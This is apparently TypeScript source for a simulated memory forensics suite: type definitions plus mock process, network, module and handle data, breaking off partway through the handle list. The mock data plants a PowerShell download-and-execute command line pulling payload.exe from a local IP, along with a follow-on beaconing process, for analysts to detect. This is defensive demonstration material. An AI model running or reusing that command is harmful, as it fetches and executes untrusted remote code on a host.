/**
 * Memory Forensics Suite (SECURITI)
 * ====================================
 * Comprehensive memory forensics analysis platform for incident response,
 * malware analysis, and digital investigations.
 * 
 * WARNING: This tool is designed exclusively for authorized security testing,
 * educational purposes, and legitimate forensic analysis. All data shown
 * is simulated for demonstration purposes.
 * 
 * @version 1.0.0
 * @port 3099
 */

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface ApiResponse<T = unknown> {
  success: boolean;
  data?: T;
  error?: string;
  timestamp: string;
  module?: string;
}

interface ProcessInfo {
  pid: number;
  ppid: number;
  name: string;
  commandLine: string;
  user: string;
  sessionId: number;
  createTime: string;
  exitTime: string | null;
  memoryUsage: MemoryUsageInfo;
  threads: number;
  handles: number;
  integrityLevel: string;
  isSuspended: boolean;
  is64Bit: boolean;
  virtualSize: number;
  workingSet: number;
  peakWorkingSet: number;
  pagefileUsage: number;
}

interface MemoryUsageInfo {
  privateBytes: number;
  workingSet: number;
  virtualSize: number;
  pagefileUsage: number;
}

interface ProcessMemoryDump {
  processId: number;
  processName: string;
  regions: MemoryRegion[];
  totalSize: number;
  dumpTimestamp: string;
  hash: {
    md5: string;
    sha256: string;
  };
}

interface MemoryRegion {
  baseAddress: string;
  size: number;
  protection: string;
  type: string;
  state: string;
  containsExecutable: boolean;
  module: string | null;
  contentPreview: string;
}

interface NetworkConnection {
  pid: number;
  processName: string;
  protocol: 'TCP' | 'UDP';
  localAddress: string;
  localPort: number;
  remoteAddress: string;
  remotePort: number;
  state: string;
  connectionTime: string;
  bytesSent: number;
  bytesReceived: number;
  isEstablished: boolean;
  isLoopback: boolean;
}

interface ModuleInfo {
  name: string;
  path: string;
  baseAddress: string;
  size: number;
  fileVersion: string;
  productVersion: string;
  companyName: string;
  productName: string;
  description: string;
  timestamp: string;
  checksum: number;
  isSigned: boolean;
  signer: string | null;
  entropy: number;
  imports: string[];
  exports: number;
}

interface HandleInfo {
  handleValue: number;
  type: string;
  name: string;
  objectAddress: string;
  grantedAccess: string;
  processId: number;
  processName: string;
  details: Record<string, unknown>;
}

interface RegistryHiveAnalysis {
  hiveName: string;
  hivePath: string;
  lastWriteTime: string;
  size: number;
  keysAnalyzed: number;
  findings: RegistryFinding[];
  suspiciousEntries: SuspiciousRegistryEntry[];
}

interface RegistryFinding {
  keyPath: string;
  valueName: string;
  valueType: string;
  valueData: string;
  category: 'persistence' | 'configuration' | 'artifacts' | 'credentials' | 'evidence';
  severity: 'info' | 'low' | 'medium' | 'high' | 'critical';
  description: string;
}

interface SuspiciousRegistryEntry {
  keyPath: string;
  valueName: string;
  valueData: string;
  indicatorType: string;
  mitreTechnique: string;
  confidence: number;
}

interface CredentialEntry {
  type: 'ntlm' | 'kerberos' | 'plaintext' | 'dpapi' | 'wifi' | 'browser';
  username: string;
  domain: string;
  password?: string;
  ntlmHash?: string;
  lmHash?: string;
  kerberosTicket?: string;
  source: string;
  collectionMethod: string;
  sid?: string;
  lastLogin?: string;
  passwordAge?: number;
}

interface TimelineEvent {
  timestamp: string;
  eventType: 'process_create' | 'process_terminate' | 'module_load' | 'network_connect' | 'file_access' | 'registry_modify';
  pid: number;
  processName: string;
  details: string;
  evidence: string;
  severity: 'info' | 'suspicious' | 'malicious';
}

interface MalwareIndicator {
  id: string;
  category: 'rootkit' | 'code_injection' | 'process_hollowing' | 'dll_injection' | 'hooking' | 'privilege_escalation' | 'persistence';
  name: string;
  description: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  affectedPid: number;
  affectedProcess: string;
  indicators: string[];
  mitreAttack: string;
  confidence: number;
  recommendation: string;
}

interface HookDetectionResult {
  processId: number;
  processName: string;
  hooks: HookInfo[];
  summary: {
    iatHooks: number;
    inlineHooks: number;
    kernelHooks: number;
    totalSuspicious: number;
  };
}

interface HookInfo {
  type: 'iat' | 'inline' | 'kernel' | 'inline_kernel';
  moduleName: string;
  functionName: string;
  originalAddress: string;
  hookedAddress: string;
  hookType: string;
  detectionMethod: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  description: string;
}

interface DriverInfo {
  name: string;
  driverObject: string;
  driverStart: string;
  size: number;
  driverPath: string;
  serviceName: string;
  displayName: string;
  loadStatus: string;
  isSigned: boolean;
  signer: string | null;
  flags: DriverFlags;
  irpTable: IrpEntry[];
  devices: DeviceObject[];
  suspicionScore: number;
  indicators: string[];
}

interface DriverFlags {
  reinitialized: boolean;
  deleted: boolean;
  hidden: boolean;
  unloaded: boolean;
}

interface IrpEntry {
  majorFunction: string;
  handlerAddress: string;
  isHooked: boolean;
}

interface DeviceObject {
  name: string;
  deviceObject: string;
  deviceExtension: string;
  deviceType: string;
  characteristics: string;
}

interface StringSearchResult {
  pattern: string;
  matches: StringMatch[];
  totalMatches: number;
  searchTime: number;
  regionsSearched: number;
}

interface StringMatch {
  address: string;
  context: string;
  region: string;
  encoding: 'ascii' | 'unicode' | 'base64';
  probability: number;
}

interface PrefetchEntry {
  executableName: string;
  runCount: number;
  lastRunTime: string;
  firstRunTime: string;
  filePaths: string[];
  volumeSerial: string;
  volumeDeviceOffset: number;
  timestamps: string[];
  runTimes: number[];
  size: number;
  version: number;
}

interface BrowserArtifact {
  browser: 'chrome' | 'firefox' | 'edge' | 'ie';
  artifactType: 'history' | 'downloads' | 'cookies' | 'bookmarks' | 'passwords' | 'cache' | 'extensions';
  entries: BrowserEntry[];
  totalEntries: number;
  lastAccessed: string;
  profilePath: string;
}

interface BrowserEntry {
  url: string;
  title: string;
  visitCount: number;
  lastVisitTime: string;
  typedCount: number;
  faviconUrl?: string;
  hidden: boolean;
  data?: string;
}

interface VolatilityPlugin {
  name: string;
  category: string;
  description: string;
  version: string;
  author: string;
  outputFormat: 'table' | 'json' | 'tree' | 'graph';
  requiredProfile: string;
  dependencies: string[];
}

interface DumpMetadata {
  fileName: string;
  fileSize: number;
  creationDate: string;
  machineGuid: string;
  numberOfProcessors: number;
  pageSize: number;
  physicalMemoryRange: { start: string; end: string };
  validDump: boolean;
  dumpFormat: string;
  compressionRatio: number;
  checksum: {
    md5: string;
    sha256: string;
  };
  headerInfo: Record<string, string>;
  structureValidation: StructureValidation[];
}

interface StructureValidation {
  structure: string;
  offset: string;
  size: number;
  valid: boolean;
  expectedSignature: string;
  actualSignature: string;
}

// ============================================================================
// SIMULATED DATA GENERATORS
// ============================================================================

function generateMockProcesses(): ProcessInfo[] {
  const processes = [
    {
      pid: 4, ppid: 0, name: 'System', commandLine: '',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:12.000Z', exitTime: null,
      memoryUsage: { privateBytes: 157286400, workingSet: 125829120, virtualSize: 2147483648, pagefileUsage: 104857600 },
      threads: 156, handles: 892, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 2147483648,
      workingSet: 125829120, peakWorkingSet: 134217728, pagefileUsage: 104857600
    },
    {
      pid: 644, ppid: 4, name: 'smss.exe', commandLine: '\\SystemRoot\\System32\\smss.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:13.500Z', exitTime: null,
      memoryUsage: { privateBytes: 524288, workingSet: 786432, virtualSize: 10485760, pagefileUsage: 262144 },
      threads: 3, handles: 24, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 10485760,
      workingSet: 786432, peakWorkingSet: 1048576, pagefileUsage: 262144
    },
    {
      pid: 716, ppid: 644, name: 'csrss.exe', commandLine: 'C:\\Windows\\system32\\csrss.exe ObjectDirectory=\\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=winsrv:ConServerDllInitialization,2 ServerDll=winsrv:GdiServerDllInitialization,1 ProfileControl=Off MaxRequestThreads=16',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:14.200Z', exitTime: null,
      memoryUsage: { privateBytes: 2097152, workingSet: 3145728, virtualSize: 33554432, pagefileUsage: 1048576 },
      threads: 11, handles: 456, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 33554432,
      workingSet: 3145728, peakWorkingSet: 4194304, pagefileUsage: 1048576
    },
    {
      pid: 788, ppid: 644, name: 'wininit.exe', commandLine: 'C:\\Windows\\system32\\wininit.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:14.800Z', exitTime: null,
      memoryUsage: { privateBytes: 1572864, workingSet: 2359296, virtualSize: 25165824, pagefileUsage: 786432 },
      threads: 4, handles: 67, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 25165824,
      workingSet: 2359296, peakWorkingSet: 3145728, pagefileUsage: 786432
    },
    {
      pid: 852, ppid: 788, name: 'services.exe', commandLine: 'C:\\Windows\\system32\\services.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:15.300Z', exitTime: null,
      memoryUsage: { privateBytes: 8388608, workingSet: 12582912, virtualSize: 67108864, pagefileUsage: 4194304 },
      threads: 12, handles: 1234, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 67108864,
      workingSet: 12582912, peakWorkingSet: 16777216, pagefileUsage: 4194304
    },
    {
      pid: 884, ppid: 788, name: 'lsass.exe', commandLine: 'C:\\Windows\\system32\\lsass.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:15.700Z', exitTime: null,
      memoryUsage: { privateBytes: 67108864, workingSet: 83886080, virtualSize: 536870912, pagefileUsage: 33554432 },
      threads: 18, handles: 892, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 536870912,
      workingSet: 83886080, peakWorkingSet: 100663296, pagefileUsage: 33554432
    },
    {
      pid: 912, ppid: 788, name: 'svchost.exe', commandLine: 'C:\\Windows\\system32\\svchost.exe k netsvcs',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:16.100Z', exitTime: null,
      memoryUsage: { privateBytes: 33554432, workingSet: 50331648, virtualSize: 268435456, pagefileUsage: 16777216 },
      threads: 34, handles: 1456, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 268435456,
      workingSet: 50331648, peakWorkingSet: 67108864, pagefileUsage: 16777216
    },
    {
      pid: 1056, ppid: 788, name: 'svchost.exe', commandLine: 'C:\\Windows\\system32\\svchost.exe k local service network restricted',
      user: 'NT AUTHORITY\\LOCAL SERVICE', sessionId: 0,
      createTime: '2024-01-15T06:23:16.500Z', exitTime: null,
      memoryUsage: { privateBytes: 20971520, workingSet: 31457280, virtualSize: 167772160, pagefileUsage: 10485760 },
      threads: 18, handles: 567, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 167772160,
      workingSet: 31457280, peakWorkingSet: 41943040, pagefileUsage: 10485760
    },
    {
      pid: 1244, ppid: 852, name: 'explorer.exe', commandLine: 'C:\\Windows\\Explorer.EXE',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T06:23:22.000Z', exitTime: null,
      memoryUsage: { privateBytes: 268435456, workingSet: 335544320, virtualSize: 1073741824, pagefileUsage: 134217728 },
      threads: 56, handles: 2345, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 1073741824,
      workingSet: 335544320, peakWorkingSet: 402653184, pagefileUsage: 134217728
    },
    {
      pid: 1532, ppid: 1244, name: 'chrome.exe', commandLine: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --disable-background-networking --enable-features=NetworkService,NetworkServiceInProcess --no-sandbox',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T06:24:10.000Z', exitTime: null,
      memoryUsage: { privateBytes: 536870912, workingSet: 751619276, virtualSize: 2147483648, pagefileUsage: 268435456 },
      threads: 24, handles: 456, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 2147483648,
      workingSet: 751619276, peakWorkingSet: 858993459, pagefileUsage: 268435456
    },
    {
      pid: 2156, ppid: 1244, name: 'firefox.exe', commandLine: '"C:\\Program Files\\Mozilla Firefox\\firefox.exe" -contentproc --channel="5678.3.1923456789/456789"',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T06:25:30.000Z', exitTime: null,
      memoryUsage: { privateBytes: 419430400, workingSet: 524288000, virtualSize: 1610612736, pagefileUsage: 209715200 },
      threads: 18, handles: 345, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 1610612736,
      workingSet: 524288000, peakWorkingSet: 629145600, pagefileUsage: 209715200
    },
    {
      pid: 2844, ppid: 852, name: 'winlogon.exe', commandLine: 'winlogon.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 1,
      createTime: '2024-01-15T06:23:21.000Z', exitTime: null,
      memoryUsage: { privateBytes: 8388608, workingSet: 12582912, virtualSize: 67108864, pagefileUsage: 4194304 },
      threads: 5, handles: 178, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 67108864,
      workingSet: 12582912, peakWorkingSet: 16777216, pagefileUsage: 4194304
    },
    {
      pid: 3156, ppid: 912, name: 'taskhostw.exe', commandLine: 'taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA116A7E8}',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T06:23:25.000Z', exitTime: null,
      memoryUsage: { privateBytes: 10485760, workingSet: 15728640, virtualSize: 83886080, pagefileUsage: 5242880 },
      threads: 8, handles: 234, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 83886080,
      workingSet: 15728640, peakWorkingSet: 20971520, pagefileUsage: 5242880
    },
    {
      pid: 3924, ppid: 1244, name: 'cmd.exe', commandLine: 'C:\\Windows\\system32\\cmd.exe',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T07:15:00.000Z', exitTime: null,
      memoryUsage: { privateBytes: 4194304, workingSet: 6291456, virtualSize: 33554432, pagefileUsage: 2097152 },
      threads: 1, handles: 45, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 33554432,
      workingSet: 6291456, peakWorkingSet: 8388608, pagefileUsage: 2097152
    },
    {
      pid: 4567, ppid: 3924, name: 'powershell.exe', commandLine: 'powershell.exe -NoExit -Command "Invoke-WebRequest -Uri http://192.168.1.100/payload.exe -OutFile C:\\Users\\Public\\update.exe; Start-Process C:\\Users\\Public\\update.exe"',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T07:16:30.000Z', exitTime: null,
      memoryUsage: { privateBytes: 134217728, workingSet: 201326592, virtualSize: 536870912, pagefileUsage: 67108864 },
      threads: 12, handles: 234, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 536870912,
      workingSet: 201326592, peakWorkingSet: 268435456, pagefileUsage: 67108864
    },
    {
      pid: 5123, ppid: 1244, name: 'notepad++.exe', commandLine: '"C:\\Program Files\\Notepad++\\notepad++.exe" "C:\\Users\\Admin\\Documents\\notes.txt"',
      user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
      createTime: '2024-01-15T08:00:00.000Z', exitTime: null,
      memoryUsage: { privateBytes: 52428800, workingSet: 67108864, virtualSize: 268435456, pagefileUsage: 26214400 },
      threads: 8, handles: 189, integrityLevel: 'Medium',
      isSuspended: false, is64Bit: true, virtualSize: 268435456,
      workingSet: 67108864, peakWorkingSet: 83886080, pagefileUsage: 26214400
    },
    {
      pid: 5890, ppid: 852, name: 'spoolsv.exe', commandLine: 'C:\\Windows\\System32\\spoolsv.exe',
      user: 'NT AUTHORITY\\SYSTEM', sessionId: 0,
      createTime: '2024-01-15T06:23:17.000Z', exitTime: null,
      memoryUsage: { privateBytes: 16777216, workingSet: 25165824, virtualSize: 134217728, pagefileUsage: 8388608 },
      threads: 12, handles: 345, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 134217728,
      workingSet: 25165824, peakWorkingSet: 33554432, pagefileUsage: 8388608
    },
    {
      pid: 6234, ppid: 852, name: 'sqlservr.exe', commandLine: '-d C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\DATA\\master.mdf -l C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\DATA\\mastlog.ldf -e C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\LOG\\ERRORLOG',
      user: 'NT AUTHORITY\\NETWORK SERVICE', sessionId: 0,
      createTime: '2024-01-15T06:23:45.000Z', exitTime: null,
      memoryUsage: { privateBytes: 2147483648, workingSet: 2684354560, virtualSize: 8589934592, pagefileUsage: 1073741824 },
      threads: 89, handles: 2345, integrityLevel: 'System',
      isSuspended: false, is64Bit: true, virtualSize: 8589934592,
      workingSet: 2684354560, peakWorkingSet: 3221225472, pagefileUsage: 1073741824
    }
  ];
  
  // Add some suspicious processes for demo
  processes.push({
    pid: 9999, ppid: 4567, name: 'update.exe', commandLine: 'C:\\Users\\Public\\update.exe --silent --persist',
    user: 'DESKTOP-ABC123\\Administrator', sessionId: 1,
    createTime: '2024-01-15T07:17:00.000Z', exitTime: null,
    memoryUsage: { privateBytes: 67108864, workingSet: 83886080, virtualSize: 536870912, pagefileUsage: 33554432 },
    threads: 6, handles: 123, integrityLevel: 'Medium',
    isSuspended: false, is64Bit: true, virtualSize: 536870912,
    workingSet: 83886080, peakWorkingSet: 100663296, pagefileUsage: 33554432
  });
  
  return processes;
}

function generateMockNetworkConnections(): NetworkConnection[] {
  return [
    {
      pid: 1532, processName: 'chrome.exe', protocol: 'TCP',
      localAddress: '192.168.1.100', localPort: 54321,
      remoteAddress: '142.250.185.206', remotePort: 443,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T09:00:00.000Z',
      bytesSent: 15234, bytesReceived: 523456, isEstablished: true, isLoopback: false
    },
    {
      pid: 1532, processName: 'chrome.exe', protocol: 'TCP',
      localAddress: '192.168.1.100', localPort: 54322,
      remoteAddress: '172.217.164.110', remotePort: 443,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T09:05:00.000Z',
      bytesSent: 8923, bytesReceived: 234567, isEstablished: true, isLoopback: false
    },
    {
      pid: 2156, processName: 'firefox.exe', protocol: 'TCP',
      localAddress: '192.168.1.100', localPort: 54323,
      remoteAddress: '103.254.113.98', remotePort: 443,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T09:10:00.000Z',
      bytesSent: 5678, bytesReceived: 123456, isEstablished: true, isLoopback: false
    },
    {
      pid: 4567, processName: 'powershell.exe', protocol: 'TCP',
      localAddress: '192.168.1.100', localPort: 54324,
      remoteAddress: '192.168.1.100', remotePort: 445,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T07:16:35.000Z',
      bytesSent: 15234, bytesReceived: 89234, isEstablished: true, isLoopback: false
    },
    {
      pid: 9999, processName: 'update.exe', protocol: 'TCP',
      localAddress: '192.168.1.100', localPort: 54325,
      remoteAddress: '45.33.32.156', remotePort: 4444,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T07:17:05.000Z',
      bytesSent: 45678, bytesReceived: 23456, isEstablished: true, isLoopback: false
    },
    {
      pid: 9999, processName: 'update.exe', protocol: 'UDP',
      localAddress: '192.168.1.100', localPort: 54326,
      remoteAddress: '45.33.32.156', remotePort: 53,
      state: '', connectionTime: '2024-01-15T07:17:10.000Z',
      bytesSent: 123, bytesReceived: 456, isEstablished: true, isLoopback: false
    },
    {
      pid: 884, processName: 'lsass.exe', protocol: 'TCP',
      localAddress: '0.0.0.0', localPort: 49668,
      remoteAddress: '0.0.0.0', remotePort: 0,
      state: 'LISTENING', connectionTime: '2024-01-15T06:23:15.700Z',
      bytesSent: 0, bytesReceived: 0, isEstablished: false, isLoopback: false
    },
    {
      pid: 6234, processName: 'sqlservr.exe', protocol: 'TCP',
      localAddress: '0.0.0.0', localPort: 1433,
      remoteAddress: '0.0.0.0', remotePort: 0,
      state: 'LISTENING', connectionTime: '2024-01-15T06:23:45.000Z',
      bytesSent: 0, bytesReceived: 0, isEstablished: false, isLoopback: false
    },
    {
      pid: 4, processName: 'System', protocol: 'TCP',
      localAddress: '0.0.0.0', localPort: 445,
      remoteAddress: '0.0.0.0', remotePort: 0,
      state: 'LISTENING', connectionTime: '2024-01-15T06:23:12.000Z',
      bytesSent: 0, bytesReceived: 0, isEstablished: false, isLoopback: false
    },
    {
      pid: 1244, processName: 'explorer.exe', protocol: 'TCP',
      localAddress: '127.0.0.1', localPort: 54327,
      remoteAddress: '127.0.0.1', remotePort: 59886,
      state: 'ESTABLISHED', connectionTime: '2024-01-15T06:23:22.500Z',
      bytesSent: 2345, bytesReceived: 5678, isEstablished: true, isLoopback: true
    }
  ];
}

function generateMockModules(): ModuleInfo[] {
  return [
    {
      name: 'ntdll.dll', path: 'C:\\Windows\\System32\\ntdll.dll',
      baseAddress: '0x7FF900000000', size: 1835008,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'NT Layer DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00123456, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.23, imports: ['KERNEL32.dll', 'ADVAPI32.dll'], exports: 1542
    },
    {
      name: 'kernel32.dll', path: 'C:\\Windows\\System32\\kernel32.dll',
      baseAddress: '0x7FF901000000', size: 1310720,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Windows NT BASE API Client DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00234567, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.45, imports: ['ntdll.dll', 'KERNELBASE.dll'], exports: 1876
    },
    {
      name: 'kernelbase.dll', path: 'C:\\Windows\\System32\\kernelbase.dll',
      baseAddress: '0x7FF902000000', size: 3145728,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Windows NT BASE API Client DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00345678, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.31, imports: ['ntdll.dll'], exports: 2456
    },
    {
      name: 'advapi32.dll', path: 'C:\\Windows\\System32\\advapi32.dll',
      baseAddress: '0x7FF903000000', size: 1048576,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Advanced Windows 32 Base API DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00456789, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.18, imports: ['kernel32.dll', 'KERNELBASE.dll'], exports: 876
    },
    {
      name: 'user32.dll', path: 'C:\\Windows\\System32\\user32.dll',
      baseAddress: '0x7FF904000000', size: 786432,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Multi-User Windows USER API Client DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00567890, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.52, imports: ['kernel32.dll', 'gdi32.dll'], exports: 1123
    },
    {
      name: 'crypt32.dll', path: 'C:\\Windows\\System32\\crypt32.dll',
      baseAddress: '0x7FF905000000', size: 1179648,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Crypto API32', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00678901, isSigned: true, signer: 'Microsoft Windows',
      entropy: 5.98, imports: ['kernel32.dll', 'advapi32.dll'], exports: 654
    },
    {
      name: 'ws2_32.dll', path: 'C:\\Windows\\System32\\ws2_32.dll',
      baseAddress: '0x7FF906000000', size: 393216,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Windows Socket 2.0 32-Bit DLL', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00789012, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.11, imports: ['kernel32.dll', 'mswsock.dll'], exports: 432
    },
    {
      name: 'msvcrt.dll', path: 'C:\\Windows\\System32\\msvcrt.dll',
      baseAddress: '0x7FF907000000', size: 720896,
      fileVersion: '7.0.19041.3693', productVersion: '7.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Microsoft® C Runtime Library', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00890123, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.34, imports: ['kernel32.dll'], exports: 789
    },
    {
      name: 'sechost.dll', path: 'C:\\Windows\\System32\\sechost.dll',
      baseAddress: '0x7FF908000000', size: 196608,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Host for SCM/RPC functions', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00901234, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.02, imports: ['kernel32.dll', 'advapi32.dll'], exports: 234
    },
    {
      name: 'rpcrt4.dll', path: 'C:\\Windows\\System32\\rpcrt4.dll',
      baseAddress: '0x7FF909000000', size: 1572864,
      fileVersion: '10.0.19041.3693', productVersion: '10.0.19041.3693',
      companyName: 'Microsoft Corporation', productName: 'Microsoft® Windows® Operating System',
      description: 'Remote Procedure Call Runtime', timestamp: '2024-01-15T06:23:12.000Z',
      checksum: 0x00912345, isSigned: true, signer: 'Microsoft Windows',
      entropy: 6.28, imports: ['kernel32.dll', 'rpcns4.dll'], exports: 567
    },
    {
      name: 'suspicious.dll', path: 'C:\\Temp\\suspicious.dll',
      baseAddress: '0x7FFA00000000', size: 262144,
      fileVersion: '1.0.0.0', productVersion: '1.0.0.0',
      companyName: 'Unknown', productName: 'Unknown',
      description: '', timestamp: '2024-01-15T07:17:00.000Z',
      checksum: 0xDEADBEEF, isSigned: false, signer: null,
      entropy: 7.82, imports: ['kernel32.dll', 'ntdll.dll', 'user32.dll'], exports: 3
    }
  ];
}

function generateMockHandles(): HandleInfo[] {
  return [
    {
      handleValue: 0x04, type: 'File', name: '\\Device\\HarddiskVolume3\\Windows\\System32\\config\\SAM',
      objectAddress: '0xFFFF8001A2B3C4D5', grantedAccess: '0x0012019F',
      processId: 884, processName: 'lsass.exe',
      details: { fileType: 'Disk File', accessMask: 'Read/Write/Delete' }
    },
    {
      handleValue: 0x08, type: 'File', name: '\\Device\\HarddiskVolume3\\Windows\\System32\\config\\SECURITY',
      objectAddress: '0xFFFF8001A2B3C4D6', grantedAccess: '0x00120089',
      processId: 884, processName: 'lsass.exe',
      details: { fileType: 'Disk File', accessMask: 'Read/Write' }
    },
    {
      handleValue: 0x0C, type: 'Key', name: '\\REGISTRY\\MACHINE\\SAM',
      objectAddress: '0xFFFF8001A2B3C4D7', grantedAccess: '0x000F003F',
      processId: 884, processName: 'lsass.exe',
      details: { keyClass: 'Registry Key', accessMask: 'All Access' }
    },
    {
      handleValue: 0x10, type: 'Key', name: '\\REGISTRY\\MACHINE\\SECURITY',
      objectAddress: '0xFFFF8001A2B3C4D8', grantedAccess: '0x00020019',
      processId: 884, processName: 'lsass.exe',
      details: { keyClass: 'Registry Key', accessMask: 'Read/Write' }
    },
    {
      handleValue: 0x14, type: 'Mutant', name: '\\BaseNamedObjects\\LSA_AUTHENTICATION_INITIALIZED',
      objectAddress: '0xFFFF8001A2B3C4D9', grantedAccess: '0x001FFFFF',
      processId: 884, processName: 'lsass.exe',
      details: { mutantState: 'Not Owned', count: 1 }
    },
    {
      handleValue: 0x18, type: 'File', name: '\\Device\\HarddiskVolume3\\Windows\\System32\\config\\SOFTWARE',
      objectAddress: '0xFFFF8001A2B3C4DA', grantedAccess: '0x0012019F',
      processId: 852, processName: 'services.exe',
      details: { fileType: 'Disk File', accessMask: 'Read/Write/Delete' }
    },
    {
      handleValue: 0x1C, type: 'Key', name: '\\REGISTRY\\MACHINE\\SYSTEM\\CurrentControlSet\\Services',
      objectAddress: '0xFFFF8001A2B3C4DB', grantedAccess: '0x000F003F',
      processId: 852, processName: 'services.exe',
      details: { keyClass: 'Registry Key', accessMask: 'All Access' }
    },
    {
      handleValue: 0x20, type: 'Process', name: 'System (PID: 4)',
      objectAddress: '0xFFFF8001A2B3C4DC', grantedAccess: '0x001FFFFF',
      processId: 9999, processName: 'update.exe',
      details: { processAccess: 'All Access', suspicious: true }
    },
    {
      handleValue: 0x24, type: 'Thread', name: 'System:0 (TID: 100)',
      objectAddress: '0xFFFF8001A2B3C4DD', grantedAccess: '0x001FFFFF',
      processId: 9999, processName: 'update.exe',
      details: { threadAccess: 'All Access', suspicious: true }
    },
    {
      handleValue: 0x28, type: 'File', name: '\\Device\\HarddiskVolume3\\Users\\Public\\update.exe',
      objectAddress: '0xFFFF8001A2B3C4DE', grantedAccess: '0x10000000',
      processId: 9999, processName: 'update.exe',
      details: { fileType: 'Disk File', accessMask: 'Execute', suspicious: true }
    },
    {
      handleValue: 0x2C, type: 'Mutant', name: '\\BaseNamedObjects\\Global\\MalwarePersistenceMutex_v2',
